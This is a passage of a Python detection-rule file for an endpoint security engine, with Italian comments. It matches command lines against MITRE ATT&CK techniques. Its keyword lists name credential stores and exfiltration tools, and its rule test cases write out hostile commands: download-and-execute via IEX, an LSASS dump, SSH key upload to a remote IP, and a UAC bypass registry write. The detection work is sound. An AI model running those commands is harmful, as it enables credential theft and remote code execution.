        return RuleResult(triggered=False)
    name = _base_name_lower(event)
    critical = {
        "svchost", "lsass", "services", "winlogon", "csrss", "wininit",
        "smss", "spoolsv", "taskhostw", "lsm", "winlogon",
    }
    if name not in critical:
        return RuleResult(triggered=False)
    if "/windows/system32/" in path or "/windows/syswow64/" in path:
        return RuleResult(triggered=False)
    if name == "explorer" and path in ("/windows/explorer.exe",):
        return RuleResult(triggered=False)
    return RuleResult(
        triggered=True, severity=SEV_HIGH, confidence="high",
        description=(f"System binary name '{event.process_name}' running from non-standard path "
                     f"'{event.process_path}' (possible masquerading)."),
        mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion",
        mitre_technique="Masquerading: Match Legitimate Name or Location",
        mitre_technique_id="T1036.005",
    )


def rule_uac_bypass(event: EventSchema) -> RuleResult:
    """UAC bypass via fodhelper/computerdefaults/ms-settings registry."""
    cmd = _cmd(event)
    if not cmd:
        return RuleResult(triggered=False)
    low = cmd.lower()
    ms_settings = "ms-settings\\shell\\open\\command" in low or "mscfile\\shell\\open\\command" in low
    helper = any(m in low for m in ("fodhelper", "computerdefaults", "sdclt.exe /kickoffelev"))
    reg_write = any(m in low for m in ("reg add", "reg.exe add", "set-itemproperty", "new-itemproperty"))
    if not (ms_settings or (helper and reg_write)):
        return RuleResult(triggered=False)
    return RuleResult(
        triggered=True, severity=SEV_HIGH, confidence="high",
        description=f"UAC bypass command line by '{event.process_name}': '{cmd[:220]}'.",
        mitre_tactic_id="TA0004", mitre_tactic="Privilege Escalation",
        mitre_technique="Abuse Elevation Control Mechanism: Bypass User Account Control",
        mitre_technique_id="T1548.002",
    )


def rule_lateral_remote_execution(event: EventSchema) -> RuleResult:
    """Esecuzione remota laterale (PsExec/WMI/WinRM/SMB)."""
    cmd = _cmd(event)
    if not cmd:
        return RuleResult(triggered=False)
    low = cmd.lower()
    patterns = (
        r"\bpsexec(?:64)?(?:\.exe)?\s+\\\\",
        r"\bwinrs(?:\.exe)?\s+-r:",
        r"\bwmic(?:\.exe)?\s+.*?/node:",
        r"\bschtasks(?:\.exe)?\s+.*?/s\s+",
        r"\bsc(?:\.exe)?\s+\\\\[^\s]+\s+create\b",
        r"\b(?:evil-winrm|wmiexec)\b",
    )
    if not any(re.search(p, low) for p in patterns):
        return RuleResult(triggered=False)
    return RuleResult(
        triggered=True, severity=SEV_HIGH, confidence="high",
        description=f"Remote/lateral execution command by '{event.process_name}': '{cmd[:220]}'.",
        mitre_tactic_id="TA0008", mitre_tactic="Lateral Movement",
        mitre_technique="Remote Services: SMB/Windows Admin Shares",
        mitre_technique_id="T1021.002",
    )


def rule_browser_credential_access(event: EventSchema) -> RuleResult:
    """Accesso a store credenziali browser (Login Data/logins.json)."""
    cmd = _cmd(event)
    if not cmd:
        return RuleResult(triggered=False)
    low = cmd.lower()
    targets = (
        "login data", "logins.json", "key4.db", "cookies.sqlite",
        "local state", "web data", "microsoft\\credentials",
    )
    access = (
        "copy ", "7z", "rar", "sqlite3", "get-content", "type ", "cat ",
        "upload", "-f @", "--form", "select ",
    )
    if not (any(t in low for t in targets) and any(a in low for a in access)):
        return RuleResult(triggered=False)
    return RuleResult(
        triggered=True, severity=SEV_MEDIUM, confidence="medium",
        description=f"Browser credential store access by '{event.process_name}': '{cmd[:220]}'.",
        mitre_tactic_id="TA0006", mitre_tactic="Credential Access",
        mitre_technique="Credentials from Password Stores: Credentials from Web Browsers",
        mitre_technique_id="T1555.003",
    )


def rule_wmi_event_subscription(event: EventSchema) -> RuleResult:
    """Persistenza tramite WMI event subscription."""
    cmd = _cmd(event)
    if not cmd:
        return RuleResult(triggered=False)
    low = cmd.lower()
    markers = (
        "root\\subscription", "commandlineeventconsumer", "activescripteventconsumer",
        "register-wmievent", "set-wmiinstance",
    )
    if not any(m in low for m in markers):
        return RuleResult(triggered=False)
    return RuleResult(
        triggered=True, severity=SEV_HIGH, confidence="high",
        description=f"WMI event subscription persistence by '{event.process_name}': '{cmd[:220]}'.",
        mitre_tactic_id="TA0003", mitre_tactic="Persistence",
        mitre_technique="Event Triggered Execution: Windows Management Instrumentation Event Subscription",
        mitre_technique_id="T1546.003",
    )


def rule_archive_sensitive_staging(event: EventSchema) -> RuleResult:
    """Archiviazione di dati sensibili con utility (staging/esfiltrazione)."""
    cmd = _cmd(event)
    if not cmd:
        return RuleResult(triggered=False)
    low = cmd.lower()
    tool = any(m in low for m in ("7z ", "7za ", "rar ", "winrar", "zip ", "tar ", "makecab "))
    sensitive = any(m in low for m in (
        "ntds.dit", "lsass", "login data", "logins.json", "key4.db",
        "\\documents", "\\desktop", "\\.ssh", ".ssh\\", "wallet.dat",
        "\\sam", "\\security", "kdbx", "credentials",
    ))
    if not (tool and sensitive):
        return RuleResult(triggered=False)
    return RuleResult(
        triggered=True, severity=SEV_MEDIUM, confidence="medium",
        description=f"Sensitive data archive staging by '{event.process_name}': '{cmd[:220]}'.",
        mitre_tactic_id="TA0009", mitre_tactic="Collection",
        mitre_technique="Archive Collected Data: Archive via Utility",
        mitre_technique_id="T1560.001",
    )


def rule_http_sensitive_exfiltration(event: EventSchema) -> RuleResult:
    """Upload HTTP/cloud di file sensibili (esfiltrazione)."""
    cmd = _cmd(event)
    if not cmd:
        return RuleResult(triggered=False)
    low = cmd.lower()
    upload = any(m in low for m in (
        "--upload-file", "curl ", "curl.exe " , "wget --post-file", " -f @",
        "rclone copy", "rclone sync", "aws s3 cp", "azcopy copy",
    ))
    remote = any(m in low for m in ("http://", "https://", "ftp://", "s3://", "remote:"))
    local_only = any(m in low for m in ("localhost", "127.0.0.1", "192.168.", "10.0."))
    sensitive = any(m in low for m in (
        "login data", "logins.json", "key4.db", "ntds.dit",
        r"\sam", "/sam", r"\.ssh", ".ssh\\", "wallet.dat", "kdbx",
        "credentials",
    ))
    if not (upload and remote and not local_only and sensitive):
        return RuleResult(triggered=False)
    return RuleResult(
        triggered=True, severity=SEV_HIGH, confidence="medium",
        description=f"Possible sensitive exfiltration upload by '{event.process_name}': '{cmd[:220]}'.",
        mitre_tactic_id="TA0010", mitre_tactic="Exfiltration",
        mitre_technique="Exfiltration Over C2 Channel", mitre_technique_id="T1041",
    )


# ═══════════════════════════════════════════════════════════════════
#  HELPERS
# ═══════════════════════════════════════════════════════════════════

_PRIVATE_V4 = re.compile(r'^(10\.|172\.(1[6-9]|2\d|3[01])\.|192\.168\.|127\.|169\.254\.|0\.|100\.(6[4-9]|[7-9]\d|1[01]\d|12[0-7])\.)')
_PRIVATE_V6 = re.compile(r'^(::1$|::ffff:|fe80:|fc00:|fd[0-9a-f]{2}:|fec0:)', re.IGNORECASE)


def _is_private_ip(ip: str) -> bool:
    """IPv4 (incl. CGNAT 100.64/10) + IPv6 (loopback, link-local, ULA).
    Unica implementazione condivisa (audit: ce n'erano due divergenti)."""
    s = (ip or "").strip().strip("[]").split("%")[0]
    if not s:
        return True
    if ":" in s:
        return bool(_PRIVATE_V6.match(s))
    return bool(_PRIVATE_V4.match(s))

# ═══════════════════════════════════════════════════════════════════
#  STATIC RULES REGISTRY
# ═══════════════════════════════════════════════════════════════════

STATIC_RULES = [
    StaticRule(rule_id="AEGIS-S001", version="1.0", confidence="high",
               name="Known Attack Tool", severity=SEV_CRITICAL,
               description="Detects 200+ known attack tools, credential dumpers, scanners, RATs, ransomware, etc.",
               mitre_tactic_id="TA0002", mitre_tactic="Execution", mitre_technique="User Execution: Malicious File",
               mitre_technique_id="T1204.002", sub_technique="Malicious File", fn=rule_known_attack_tool),
    StaticRule(rule_id="AEGIS-S002", version="1.0", confidence="high",
               name="Suspicious Parent-Child", severity=SEV_CRITICAL,
               description="Anomalous process lineage: Office, browser, PDF reader spawning script interpreters.",
               mitre_tactic_id="TA0002", mitre_tactic="Execution", mitre_technique="Command and Scripting Interpreter",
               mitre_technique_id="T1059", sub_technique="Varies by interpreter", fn=rule_suspicious_parent_child),
    StaticRule(rule_id="AEGIS-S003", version="1.0", confidence="high",
               name="Malware Family", severity=SEV_HIGH,
               description="Process names matching known malware family patterns (trojan, backdoor, miner, ransomware, etc.). MITRE varies per matched family at runtime (see alert fields).",
               mitre_tactic_id="TA0002", mitre_tactic="Execution", mitre_technique="User Execution: Malicious File",
               mitre_technique_id="T1204.002", sub_technique="Varies by matched family", fn=rule_malware_family),
    StaticRule(rule_id="AEGIS-S004", version="1.0", confidence="medium",
               name="Suspicious Execution Path", severity=SEV_HIGH,
               description="Processes executing from temp, downloads, cache, public, or other suspicious paths.",
               mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion", mitre_technique="Masquerading: Match Legitimate Name or Location",
               mitre_technique_id="T1036.005", sub_technique="Match Legitimate Name or Location", fn=rule_suspicious_execution_path),
    StaticRule(rule_id="AEGIS-S005", version="1.0", confidence="medium",
               name="Privilege Escalation", severity=SEV_HIGH,
               description="Desktop/user apps running with SYSTEM/root privileges.",
               mitre_tactic_id="TA0004", mitre_tactic="Privilege Escalation", mitre_technique="Access Token Manipulation",
               mitre_technique_id="T1134", fn=rule_privilege_escalation),
    StaticRule(rule_id="AEGIS-S006", version="1.0", confidence="high",
               name="Double Extension", severity=SEV_HIGH,
               description="Files with double extensions indicating masquerading attacks.",
               mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion", mitre_technique="Masquerading: Double File Extension",
               mitre_technique_id="T1036.007", sub_technique="Double File Extension", fn=rule_double_extension),
    StaticRule(rule_id="AEGIS-S007", version="1.1", confidence="high",
               name="Encoded Command", severity=SEV_HIGH,
               description="Base64 encoded or obfuscated commands indicating payload delivery.",
               mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion", mitre_technique="Obfuscated Files or Information: Command Obfuscation",
               mitre_technique_id="T1027.010", sub_technique="Command Obfuscation", fn=rule_encoded_command),
    StaticRule(rule_id="AEGIS-S008", version="1.0", confidence="medium",
               name="Persistence Path", severity=SEV_HIGH,
               description="Process executing from persistence locations (startup, cron, systemd, launchd).",
               mitre_tactic_id="TA0003", mitre_tactic="Persistence", mitre_technique="Boot or Logon Autostart Execution",
               mitre_technique_id="T1547", sub_technique="Varies by platform", fn=rule_persistence_path),
    StaticRule(rule_id="AEGIS-S009", version="1.1", confidence="low",
               name="Script Interpreter Abuse", severity=SEV_MEDIUM,
               description="Script interpreters like PowerShell, cmd, bash, Python, Perl, etc. detected.",
               mitre_tactic_id="TA0002", mitre_tactic="Execution", mitre_technique="Command and Scripting Interpreter",
               mitre_technique_id="T1059", sub_technique="Varies by interpreter", fn=rule_script_interpreter_abuse),
    StaticRule(rule_id="AEGIS-S010", version="1.0", confidence="low",
               name="Network Tool in Suspicious Path", severity=SEV_MEDIUM,
               description="Network reconnaissance tools executed from suspicious directories.",
               mitre_tactic_id="TA0007", mitre_tactic="Discovery", mitre_technique="System Network Configuration Discovery",
               mitre_technique_id="T1016", fn=rule_network_tool),
    StaticRule(rule_id="AEGIS-S011", version="1.0", confidence="medium",
               name="DLL Hijacking", severity=SEV_HIGH,
               description="DLL loaded from suspicious/user-writable path indicating possible DLL hijacking.",
               mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion", mitre_technique="Hijack Execution Flow: DLL Side-Loading",
               mitre_technique_id="T1574.002", sub_technique="DLL Side-Loading", fn=rule_dll_hijack_path),
    StaticRule(rule_id="AEGIS-S012", version="1.1", confidence="medium",
               name="LOLBin Abuse", severity=SEV_HIGH,
               description="Living-off-the-land binary executed from non-standard path.",
               mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion", mitre_technique="System Binary Proxy Execution",
               mitre_technique_id="T1218", sub_technique="Varies by LOLBin", fn=rule_lolbin_usage),
    StaticRule(rule_id="AEGIS-S013", version="1.0", confidence="low",
               name="High Thread Count", severity=SEV_MEDIUM,
               description="Process with abnormally high thread count indicating possible injection.",
               mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion", mitre_technique="Process Injection",
               mitre_technique_id="T1055", fn=rule_high_thread_count),
    StaticRule(rule_id="AEGIS-S014", version="1.0", confidence="low",
               name="Network Beacon", severity=SEV_MEDIUM,
               description="Process with outbound connections to public IPs — possible C2 beacon.",
               mitre_tactic_id="TA0011", mitre_tactic="Command and Control", mitre_technique="Application Layer Protocol",
               mitre_technique_id="T1071", fn=rule_network_beacon),
    StaticRule(rule_id="AEGIS-S015", version="1.0", confidence="medium",
               name="Persistence Autorun", severity=SEV_HIGH,
               description="Process name mimics common persistence or masquerades as legitimate software.",
               mitre_tactic_id="TA0003", mitre_tactic="Persistence", mitre_technique="Boot or Logon Autostart Execution",
               mitre_technique_id="T1547", fn=rule_persistence_autorun),
    StaticRule(rule_id="AEGIS-S016", version="1.0", confidence="high",
               name="Autorun Registry Write", severity=SEV_HIGH,
               description="Run/RunOnce registry key written (runtime persistence, invisible to the startup snapshot).",
               mitre_tactic_id="TA0003", mitre_tactic="Persistence", mitre_technique="Registry Run Keys / Startup Folder",
               mitre_technique_id="T1547.001", fn=rule_autorun_registry_write),
    StaticRule(rule_id="AEGIS-S017", version="1.0", confidence="high",
               name="Scheduled Task Creation", severity=SEV_HIGH,
               description="Scheduled task created; CRITICAL when the action runs a script interpreter or LOLBin.",
               mitre_tactic_id="TA0003", mitre_tactic="Persistence", mitre_technique="Scheduled Task/Job",
               mitre_technique_id="T1053.005", fn=rule_scheduled_task_creation),
    StaticRule(rule_id="AEGIS-S018", version="1.0", confidence="medium",
               name="Discovery Commands", severity=SEV_MEDIUM,
               description="Local account/group/privilege enumeration (whoami /all, net user, net localgroup, quser).",
               mitre_tactic_id="TA0007", mitre_tactic="Discovery", mitre_technique="System Owner/User Discovery",
               mitre_technique_id="T1033", fn=rule_discovery_commands),
    StaticRule(rule_id="AEGIS-S019", version="1.0", confidence="high",
               name="Security Control Tampering", severity=SEV_CRITICAL,
               description="Security product/service disabled or killed, Defender exclusions added, host firewall turned off, audit policy cleared.",
               mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion", mitre_technique="Impair Defenses",
               mitre_technique_id="T1562", sub_technique="Varies (tools/firewall/audit)", fn=rule_security_control_tampering),
    StaticRule(rule_id="AEGIS-S020", version="1.0", confidence="high",
               name="Event Log Clearing", severity=SEV_CRITICAL,
               description="Windows event log cleared or disabled (wevtutil cl, Clear-EventLog, wevtutil sl /e:false).",
               mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion", mitre_technique="Indicator Removal: Clear Windows Event Logs",
               mitre_technique_id="T1070.001", fn=rule_event_log_clearing),
    StaticRule(rule_id="AEGIS-S021", version="1.0", confidence="high",
               name="Recovery Destruction", severity=SEV_CRITICAL,
               description="Backup catalog, shadow copies or Windows recovery disabled/deleted (ransomware preparation).",
               mitre_tactic_id="TA0040", mitre_tactic="Impact", mitre_technique="Inhibit System Recovery",
               mitre_technique_id="T1490", fn=rule_recovery_destruction),
    StaticRule(rule_id="AEGIS-S022", version="1.0", confidence="medium",
               name="Kernel Module Change", severity=SEV_MEDIUM,
               description="Kernel module added or removed (/proc/modules diff); removal is HIGH because it can hide a rootkit.",
               mitre_tactic_id="TA0003", mitre_tactic="Persistence", mitre_technique="Kernel Modules and Extensions",
               mitre_technique_id="T1547.006", sub_technique="Kernel Modules and Extensions", fn=rule_kernel_module_change),
    StaticRule(rule_id="AEGIS-S023", version="1.0", confidence="high",
               name="Download and Execute", severity=SEV_HIGH,
               description="Download utility or interpreter fetches remote content and executes it in the same command line.",
               mitre_tactic_id="TA0011", mitre_tactic="Command and Control",
               mitre_technique="Ingress Tool Transfer", mitre_technique_id="T1105",
               sub_technique="Download-and-execute CLI", fn=rule_download_execute,
               conditions=("command_line contains a download marker (curl/wget/certutil/bitsadmin/IWR/downloadstring)",
                           "command_line executes fetched content (pipe to shell, IEX, -EncodedCommand, mshta http)"),
               false_positive_notes="Installer/CI scripts that pipe remote scripts to a shell must be allowlisted by exact path/hash; dev local build commands without remote execution are excluded.",
               test_cases=("positive: powershell -c IWR https://203.0.113.9/a.ps1 | IEX",
                           "negative: curl.exe -s http://203.0.113.9/info -o out.bin")),
    StaticRule(rule_id="AEGIS-S024", version="1.0", confidence="high",
               name="Credential Store Dump", severity=SEV_HIGH,
               description="Command line accesses LSASS, SAM/SECURITY or NTDS.dit with dumping/copying tools.",
               mitre_tactic_id="TA0006", mitre_tactic="Credential Access",
               mitre_technique="OS Credential Dumping", mitre_technique_id="T1003",
               sub_technique="LSASS Memory / SAM / NTDS", fn=rule_credential_dump,
               conditions=("command_line references lsass with procdump/comsvcs/minidump/sekurlsa",
                           "or reg save hklm\\sam / hklm\\security or ntdsutil/secretsdump copy"),
               false_positive_notes="Backup and forensic jobs that legitimately dump LSASS/SAM must be scoped by host, tool hash and change ticket.",
               test_cases=("positive: procdump.exe -ma lsass.exe lsass.dmp",
                           "negative: tasklist.exe | findstr lsass")),
    StaticRule(rule_id="AEGIS-S025", version="1.0", confidence="medium",
               name="Service Creation Persistence", severity=SEV_MEDIUM,
               description="Service creation or enablement command used for persistence (sc create, New-Service, systemctl enable, launchctl load).",
               mitre_tactic_id="TA0003", mitre_tactic="Persistence",
               mitre_technique="Create or Modify System Process", mitre_technique_id="T1543",
               sub_technique="Windows Service / Systemd / Launchd", fn=rule_service_creation,
               conditions=("command_line matches sc create, New-Service, systemctl enable, launchctl load/bootstrap"),
               false_positive_notes="Package installers and management agents legitimately register services; allowlist by exact service name and signed binary path.",
               test_cases=("positive: sc.exe create EvilSvc binPath= C:\\temp\\x.exe",
                           "negative: sc.exe query wuauserv")),
    StaticRule(rule_id="AEGIS-S026", version="1.0", confidence="high",
               name="System Binary Masquerade", severity=SEV_HIGH,
               description="Critical Windows system process name (svchost, lsass, services, winlogon) executing outside System32/SysWOW64.",
               mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion",
               mitre_technique="Masquerading: Match Legitimate Name or Location", mitre_technique_id="T1036.005",
               sub_technique="Match Legitimate Name or Location", fn=rule_system_binary_masquerade,
               conditions=("process_name is a critical Windows system binary name",
                           "process_path is present and outside C:\\Windows\\System32 or SysWOW64"),
               false_positive_notes="Renamed Windows builds or compatibility layers must be documented; missing path never triggers so evidence stays explicit.",
               test_cases=("positive: svchost.exe running from C:\\Users\\x\\Downloads\\svchost.exe",
                           "negative: svchost.exe from C:\\Windows\\System32\\svchost.exe")),
    StaticRule(rule_id="AEGIS-S027", version="1.0", confidence="high",
               name="UAC Bypass", severity=SEV_HIGH,
               description="UAC bypass via ms-settings/mscfile registry hijack or fodhelper/computerdefaults/sdclt elevation abuse.",
               mitre_tactic_id="TA0004", mitre_tactic="Privilege Escalation",
               mitre_technique="Abuse Elevation Control Mechanism: Bypass User Account Control",
               mitre_technique_id="T1548.002", sub_technique="Bypass User Account Control", fn=rule_uac_bypass,
               conditions=("command_line writes ms-settings/mscfile shell open command or combines fodhelper/computerdefaults/sdclt with a registry write"),
               false_positive_notes="Legitimate accessibility or deployment scripts touching HKCU Classes must be exceptioned by exact path/hash, never broad user prefixes.",
               test_cases=("positive: reg add HKCU\\Software\\Classes\\ms-settings\\shell\\open\\command /ve /d C:\\temp\\x.exe",
                           "negative: reg add HKCU\\Software\\Contoso\\Settings /v Theme /d dark")),
    StaticRule(rule_id="AEGIS-S028", version="1.0", confidence="high",
               name="Lateral Remote Execution", severity=SEV_HIGH,
               description="Remote execution command targeting another host (PsExec, WinRM/WinRS, WMI /node:, schtasks /s, sc remote create).",
               mitre_tactic_id="TA0008", mitre_tactic="Lateral Movement",
               mitre_technique="Remote Services: SMB/Windows Admin Shares",
               mitre_technique_id="T1021.002", sub_technique="SMB/Windows Admin Shares", fn=rule_lateral_remote_execution,
               conditions=("command_line invokes psexec/\\host, winrs -r:, wmic /node:, schtasks /s, sc \\\\host create, evil-winrm or wmiexec"),
               false_positive_notes="Sanctioned remote administration from jump hosts should be allowlisted by exact tool hash and target host.",
               test_cases=("positive: psexec.exe \\\\fs01 -s cmd.exe",
                           "negative: mstsc.exe /v:fs01")),
    StaticRule(rule_id="AEGIS-S029", version="1.0", confidence="medium",
               name="Browser Credential Access", severity=SEV_MEDIUM,
               description="Command line copies, queries or archives browser credential stores (Login Data, cookies, logins.json, key4.db).",
               mitre_tactic_id="TA0006", mitre_tactic="Credential Access",
               mitre_technique="Credentials from Password Stores: Credentials from Web Browsers",
               mitre_technique_id="T1555.003", sub_technique="Credentials from Web Browsers", fn=rule_browser_credential_access,
               conditions=("command_line names a browser credential file and an access/archive/upload tool"),
               false_positive_notes="Browser profile backup tools must be allowlisted by exact path/hash and target profile path.",
               test_cases=("positive: sqlite3.exe Cookies.sqlite 'select * from cookies'",
                           "negative: chrome.exe --profile-directory=Default")),
    StaticRule(rule_id="AEGIS-S030", version="1.0", confidence="high",
               name="WMI Event Subscription Persistence", severity=SEV_HIGH,
               description="WMI event subscription created for persistence (root\\\\subscription, CommandLineEventConsumer, Register-WmiEvent).",
               mitre_tactic_id="TA0003", mitre_tactic="Persistence",
               mitre_technique="Event Triggered Execution: Windows Management Instrumentation Event Subscription",
               mitre_technique_id="T1546.003", sub_technique="WMI Event Subscription", fn=rule_wmi_event_subscription,
               conditions=("command_line references root\\subscription, CommandLineEventConsumer, ActiveScriptEventConsumer, Register-WmiEvent or Set-WmiInstance"),
               false_positive_notes="WMI monitoring agents using subscriptions need per-hash allowlist; WMI queries alone are excluded.",
               test_cases=("positive: powershell Register-WmiEvent -Query 'select * from __InstanceCreationEvent'",
                           "negative: wmic OS get Caption")),
    StaticRule(rule_id="AEGIS-S031", version="1.0", confidence="medium",
               name="Sensitive Archive Staging", severity=SEV_MEDIUM,
               description="Archive utility (7z/rar/zip/tar/makecab) targeting credential, browser, SSH, wallet or user document paths.",
               mitre_tactic_id="TA0009", mitre_tactic="Collection",
               mitre_technique="Archive Collected Data: Archive via Utility",
               mitre_technique_id="T1560.001", sub_technique="Archive via Utility", fn=rule_archive_sensitive_staging,
               conditions=("command_line invokes an archive utility and targets a sensitive path marker"),
               false_positive_notes="Weekly backup scripts should be allowlisted by exact script path/hash and archive destination; project archives without sensitive markers do not trigger.",
               test_cases=("positive: 7z a -p C:\\temp\\a.7z C:\\Users\\u\\Documents",
                           "negative: 7z a project.zip C:\\work\\repo")),
    StaticRule(rule_id="AEGIS-S032", version="1.0", confidence="medium",
               name="Sensitive Exfiltration Upload", severity=SEV_HIGH,
               description="Upload of sensitive files via curl/wget/rclone/cloud CLI to a remote destination.",
               mitre_tactic_id="TA0010", mitre_tactic="Exfiltration",
               mitre_technique="Exfiltration Over C2 Channel", mitre_technique_id="T1041",
               sub_technique="HTTP(S)/cloud upload", fn=rule_http_sensitive_exfiltration,
               conditions=("command_line invokes an upload tool to http(s)/ftp/s3/remote with a sensitive file marker"),
               false_positive_notes="Developer uploads of source files are not sensitive; localhost/private destinations and project paths are excluded.",
               test_cases=("positive: curl.exe --upload-file C:\\Users\\u\\.ssh\\id_rsa https://203.0.113.9/u",
                           "negative: curl.exe --upload-file build.zip http://127.0.0.1:8080/u")),
]

ALL_RULES = [s.fn for s in STATIC_RULES]

RULE_BY_FN = {s.fn: s for s in STATIC_RULES}


def stamp_result(rule_fn, result: "RuleResult") -> "RuleResult":
    """Timbro identità/versione/confidenza dal registry (default: custom)."""
    meta = RULE_BY_FN.get(rule_fn)
    if meta is not None and (not result.rule_id or result.rule_id == "custom"):
        runtime_conf = result.confidence
        result.rule_id = meta.rule_id
        result.version = meta.version
        # La regola puo' pesare il contesto a runtime (es. S004: 'low' se il
        # binario e' firmato trusted, in Downloads). Il catalogo timbra solo
        # quando la regola NON ha espresso un peso proprio — il sentinel e'
        # il default del dataclass, confrontato per nome e non per stringa
        # magica duplicata (un 'medium' esplicito della regola resta suo).
        if runtime_conf == _DEFAULT_CONFIDENCE:
            result.confidence = meta.confidence
    return result


def canary_rule_ids() -> set:
    """ID regole in canary (log-only, niente alert) da env RULE_CANARY_IDS."""
    try:
        from app.core.config import settings
        raw = getattr(settings, "RULE_CANARY_IDS", "") or ""
    except Exception:
        raw = ""
    return {r.strip().upper() for r in raw.split(",") if r.strip()}


def is_canary_rule(rule_id: str) -> bool:
    return bool(rule_id) and rule_id.strip().upper() in canary_rule_ids()


# Fase 5 — spiegaabilità SOC: per ogni regola, eccezioni note e allowlist
# (casi "tranquilli" che NON devono generare alert). Serve al motore come
# supporto doc e alla UI per mostrare il razionale della detection.
RULE_NOTES: dict[str, dict] = {
    "AEGIS-S001": {
        "exceptions": ("Authorized administration/simulation tooling",
                       "Analysis sandboxes and labs (explicit allowlist)"),
        "allowlist": ("SOC-approved IT/pentest tooling",
                      "Legitimate renamed/repackaged binaries with a valid signature and known build script"),
    },
    "AEGIS-S002": {
        "exceptions": ("CI machines that run builds/packaging through an interpreter",
                       "Already-approved Office macro automation"),
        "allowlist": ("Interpreters launched by signed wrappers with a known relationship",
                      "Red-team simulations covered by a canary rule"),
    },
    "AEGIS-S003": {
        "exceptions": ("File names with 'trojan'/'miner' that are NOT executable (logs, text)",
                       "Projects whose names contain the pattern (e.g. 'ProjectRansom')"),
        "allowlist": ("Signed Microsoft binaries that contain 'password' in the name",
                      "IT tools with overlapping names (e.g. license managers' 'loader')"),
    },
    "AEGIS-S004": {
        "exceptions": ("Installers using %TEMP% as scratch space before copying into Program Files",
                       "Browsers running update helpers from their cache"),
        "allowlist": ("Approved working paths per department (documented per site)",
                      "Known CI/CD staging directories"),
    },
    "AEGIS-S005": {
        "exceptions": ("Desktop apps launched via RunAs from remote administration",
                       "Kiosks and VDIs with an execution policy"),
        "allowlist": ("Local 'operator' user profile with documented delegation",
                      "Hosts with an approved legacy 'users-as-admin' configuration"),
    },
    "AEGIS-S006": {
        "exceptions": ("Real double-extension files handled by the document management team"),
        "allowlist": ("Double-extension file types validated by DLP and signed"),
    },
    "AEGIS-S007": {
        "exceptions": ("Administrative encoded scripts already reviewed and approved",
                       "Enterprise policy passing encoded parameters from official tooling"),
        "allowlist": ("Known hashes of signed encoded scripts versioned by the SOC"),
    },
    "AEGIS-S008": {
        "exceptions": ("Enterprise software with Startup auto-update (Adobe, Java, Chrome)",
                       "Scheduled tasks created by managed software"),
        "allowlist": ("Persistence paths of approved software (software inventory)"),
    },
    "AEGIS-S009": {
        "exceptions": ("Administrators who routinely use PowerShell/scripting tools"),
        "allowlist": ("Interpreters used by known patch manager/management processes"),
    },
    "AEGIS-S010": {
        "exceptions": ("Network tooling used by the networking/sysadmin team under a change ticket"),
        "allowlist": ("Approved monitoring suites (planned nmap) from known source IPs"),
    },
    "AEGIS-S011": {
        "exceptions": ("Vendor side-by-side DLLs in AppData that are documented",
                       "Plug-ins legitimately loaded from user folders"),
        "allowlist": ("DLLs/hashes with a valid signature from approved vendors"),
    },
    "AEGIS-S012": {
        "exceptions": ("LOLBins used by documented IT automation (certutil to verify, bitsadmin to patch)"),
        "allowlist": ("Standard system32/syswow64/usr/bin paths (excluded) already handled",
                      "Signed enterprise scripts invoking LOLBins from approved paths"),
    },
    "AEGIS-S013": {
        "exceptions": ("Legitimate multithreaded processes (antivirus, databases, browsers)"),
        "allowlist": ("Processes whose historical average thread count exceeds the threshold (local baseline)"),
    },
    "AEGIS-S014": {
        "exceptions": ("Software updates/telemetry toward known public IPs",
                       "Browsers with routine HTTPS connections"),
        "allowlist": ("Domains/IPs for approved software updates (from inventory)"),
    },
    "AEGIS-S016": {
        "exceptions": ("Signed installers and updaters that legitimately register an autostart entry",
                       "Corporate software deployment that pins a Run key as part of the package"),
        "allowlist": ("Change-management record for the Run key (owner, software, date)",
                      "Publisher/signature of the writing process, when the sensor can resolve it"),
    },
    "AEGIS-S017": {
        "exceptions": ("Task Scheduler actions configured by IT maintenance windows",
                       "Backup/patch jobs created by signed management agents"),
        "allowlist": ("Task names under the company's naming convention",
                      "Signed management agent as the task creator"),
    },
    "AEGIS-S018": {
        "exceptions": ("Help desk and support scripts that enumerate local users as part of triage",
                       "Login scripts and monitoring agents"),
        "allowlist": ("Approved administrative scripts versioned by the SOC",
                      "Interactive operator sessions covered by a canary rule"),
    },
    "AEGIS-S015": {
        "exceptions": ("Vendors using similar names (e.g. legitimate 'GoogleUpdate')"),
        "allowlist": ("Process names of software installed through the software inventory"),
    },
    "AEGIS-S019": {
        "exceptions": ("Endpoint management tooling that migrates or reconfigures the AV agent",
                       "Help-desk hotfix that temporarily stops a security service"),
        "allowlist": ("Change ticket naming the service, the host and the window",
                      "Execution from a signed management agent on the management VLAN"),
    },
    "AEGIS-S020": {
        "exceptions": ("Log-rotation scripts that export before clearing, run by a scheduled job",
                       "Lab machines reset between exercises"),
        "allowlist": ("Rotation job hash and the destination of the exported logs",
                      "Hosts declared as disposable (lab image)"),
    },
    "AEGIS-S021": {
        "exceptions": ("Backup software rotating its own catalog on schedule",
                       "Lab rebuild scripts that drop shadow copies before imaging"),
        "allowlist": ("Signed backup agent with a documented retention policy",
                      "Hosts in the lab pool, excluded by site policy"),
    },
    "AEGIS-S022": {
        "exceptions": ("Container/VPN/VM tooling that loads a module on demand (overlay, br_netfilter, tun, vboxdrv)",
                       "Removable-media filesystem modules loaded by the desktop session (vfat, exfat, fuse)"),
        "allowlist": ("Module names and hashes approved by the platform team for the host role",
                      "Hosts whose baseline is captured before the maintenance window"),
    },
    "AEGIS-S023": {
        "exceptions": ("Installer/CI scripts that pipe official remote installers to a shell",
                       "Dev build commands without remote execution"),
        "allowlist": ("Exact script path/hash for approved bootstrap scripts",
                      "Pinned remote URL and signer validated by the platform team"),
    },
    "AEGIS-S024": {
        "exceptions": ("Forensic/EDR collection of LSASS or SAM under a change ticket",
                       "Backup software exporting registry hives in a maintenance window"),
        "allowlist": ("Exact tool hash and host role for sanctioned memory capture",
                      "Backup service account scoped to specific hosts"),
    },
    "AEGIS-S025": {
        "exceptions": ("Package managers and signed installers registering their own service",
                       "Management agents installed from a trusted path"),
